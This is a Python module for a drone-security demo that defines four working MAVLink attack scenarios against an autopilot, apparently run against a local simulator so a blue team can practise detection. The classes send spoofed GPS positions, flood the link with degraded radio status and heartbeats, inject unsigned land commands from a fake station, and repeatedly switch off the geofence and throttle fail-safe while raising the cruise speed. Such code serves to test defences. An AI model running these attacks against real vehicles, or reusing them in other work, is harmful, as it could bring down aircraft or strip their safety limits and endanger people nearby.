"""The four demo attack scenarios.

Each one runs in its own thread on the attack connection, which is separate
from the telemetry reader so injected traffic never fights with the live
radar. Nothing here decides whether an attack is detected; that is the Blue
Team's job.
"""

import glob
import os
import random
import threading
import time

import pandas as pd
from pymavlink import mavutil

try:
    from config import ATTACK_CONNECTION, PROCESSED_ROOT
except ImportError:
    ATTACK_CONNECTION = 'udpin:127.0.0.1:14551'
    PROCESSED_ROOT = 'Mirsad_Data/processed'


class AttackState:
    READY = "READY"
    RUNNING = "RUNNING"
    STOPPING = "STOPPING"
    FAILED = "FAILED"


class BaseAttack:
    """Thread, connection and state shared by every scenario."""

    name = "base"

    def __init__(self, connection_string=ATTACK_CONNECTION, source_system=255):
        self.connection_string = connection_string
        self.source_system = source_system
        self.connection = None
        self.connected = False
        self._running = False
        self._thread = None
        self.state = AttackState.READY
        self.last_error = None
        self.send_errors = 0

    def connect(self):
        if self.connection is None:
            self.connection = mavutil.mavlink_connection(
                self.connection_string, source_system=self.source_system
            )
            self.connection.wait_heartbeat(timeout=15)
            # wait_heartbeat gives up quietly in some pymavlink versions, so
            # check for an actual vehicle. Without MAVProxy's output channel
            # on this port the attack would otherwise "run" and inject
            # nothing, with target_system stuck at 0.
            if not self.connection.target_system:
                raise ConnectionError(
                    "no heartbeat on the attack channel. In MAVProxy run: "
                    "output add 127.0.0.1:14551"
                )
            self.connected = True

    def start(self):
        if self._running:
            return
        self._running = True
        self.connected = False
        self.send_errors = 0
        self.state = AttackState.RUNNING
        self.last_error = None
        self._thread = threading.Thread(target=self._run_safe, daemon=True)
        self._thread.start()

    def stop(self):
        self.state = AttackState.STOPPING
        self._running = False

    def is_running(self):
        return self._running

    def _run_safe(self):
        try:
            self._run()
        except Exception as e:
            self.last_error = str(e)
            self.state = AttackState.FAILED
            print(f"[{self.name}] stopped: {e}")
        else:
            self.state = AttackState.READY
        finally:
            self._running = False
            self.connected = False

    def _send(self, fn, *args, **kwargs):
        """Send one packet, counting failures instead of hiding them."""
        try:
            fn(*args, **kwargs)
        except Exception as e:
            self.send_errors += 1
            if self.last_error is None:
                self.last_error = str(e)

    def _run(self):
        raise NotImplementedError


class GPSSpoofingAttack(BaseAttack):
    """Scenario 1: GPS spoofing.

    Feeds fake GPS_INPUT packets built from a recorded dataset. If no dataset
    is present it falls back to jitter around Cairo so a demo still runs.
    """

    name = "gps_spoofing"

    def __init__(self, connection_string=ATTACK_CONNECTION,
                 dataset_folder=os.path.join(PROCESSED_ROOT, 'gps_spoofing')):
        super().__init__(connection_string)
        self.dataset_folder = dataset_folder
        self.patterns = None

    def _load_dataset(self):
        """Read the first usable CSV once, on the attack thread.

        This used to run inside the Flask request that starts the attack, which
        froze the dashboard for as long as the CSV took to parse.
        """
        for path in glob.glob(os.path.join(self.dataset_folder, "**/*.csv"), recursive=True):
            try:
                df = pd.read_csv(path)
            except Exception as e:
                print(f"[{self.name}] could not read {path}: {e}")
                continue
            cols = {c.lower(): c for c in df.columns}
            if all(k in cols for k in ('latitude_deg', 'longitude_deg', 'altitude')) or \
                    all(k in cols for k in ('lat', 'lon', 'alt')):
                print(f"[{self.name}] dataset: {path}")
                df = df.rename(columns={v: k for k, v in cols.items()})
                return df.to_dict('records')

        print(f"[{self.name}] no dataset found, using fake coordinates")
        return None

    def _run(self):
        self.connect()
        self.patterns = self._load_dataset()
        idx = 0
        base_lat, base_lon = 30.0444, 31.2357  # Cairo

        while self._running:
            if self.patterns is None:
                lat = base_lat + random.uniform(-0.05, 0.05)
                lon = base_lon + random.uniform(-0.05, 0.05)
                alt = 50.0
            else:
                row = self.patterns[idx % len(self.patterns)]
                lat = float(row.get('latitude_deg', row.get('lat')))
                lon = float(row.get('longitude_deg', row.get('lon')))
                alt = float(row.get('altitude', row.get('alt', 50.0)))
                idx += 1

            self._send(
                self.connection.mav.gps_input_send,
                0, 0, 8 | 16 | 32, 0, 0, 3,
                int(lat * 1e7), int(lon * 1e7), int(alt * 1000),
                1, 1, 0, 0, 0, 1, 1, 1, 10,
            )
            time.sleep(0.1)


class SignalJammingAttack(BaseAttack):
    """Scenario 2: signal jamming.

    Sends degraded RADIO_STATUS values and floods the channel with extra
    heartbeats, which is what a jammed link looks like from the ground station.
    """

    name = "signal_jamming"

    def _run(self):
        self.connect()
        while self._running:
            self._send(self.connection.mav.radio_status_send,
                       rssi=10, remrssi=10, txbuf=0, noise=200,
                       remnoise=200, rxerrors=999, fixed=0)
            for _ in range(20):
                self._send(self.connection.mav.heartbeat_send,
                           mavutil.mavlink.MAV_TYPE_GCS,
                           mavutil.mavlink.MAV_AUTOPILOT_INVALID, 0, 0, 0)
            time.sleep(0.2)


class CommandInjectionAttack(BaseAttack):
    """Scenario 3: command injection.

    Sends an unsigned MAV_CMD_NAV_LAND from an untrusted station (sysid 99),
    as if an attacker had taken the link. A real adversary can also spoof
    SYSID_GCS=255, which is why MAVLink2 signing is the real protocol fix.
    """

    name = "command_injection"

    def __init__(self, connection_string=ATTACK_CONNECTION):
        super().__init__(connection_string, source_system=99)

    def _run(self):
        self.connect()
        while self._running:
            self._send(self.connection.mav.command_long_send,
                       self.connection.target_system,
                       self.connection.target_component,
                       mavutil.mavlink.MAV_CMD_NAV_LAND,
                       0, 0, 0, 0, 0, 0, 0, 0)
            time.sleep(1.0)


class ParameterTamperingAttack(BaseAttack):
    """Scenario 4: parameter tampering.

    Pushes safety parameters to dangerous values in flight: a runaway cruise
    speed, the geofence off, the signal-loss fail-safe off.
    """

    name = "parameter_tampering"

    DANGEROUS_PARAMS = {
        'WPNAV_SPEED': 2000,     # normal cruise is ~250-500
        'FENCE_ENABLE': 0,
        'FS_THR_ENABLE': 0,
    }

    def _run(self):
        self.connect()
        while self._running:
            for param_name, value in self.DANGEROUS_PARAMS.items():
                self._send(self.connection.mav.param_set_send,
                           self.connection.target_system,
                           self.connection.target_component,
                           param_name.encode('utf-8'),
                           float(value),
                           mavutil.mavlink.MAV_PARAM_TYPE_REAL32)
                time.sleep(0.3)
            time.sleep(2.0)


ATTACK_REGISTRY = {
    GPSSpoofingAttack.name: GPSSpoofingAttack,
    SignalJammingAttack.name: SignalJammingAttack,
    CommandInjectionAttack.name: CommandInjectionAttack,
    ParameterTamperingAttack.name: ParameterTamperingAttack,
}
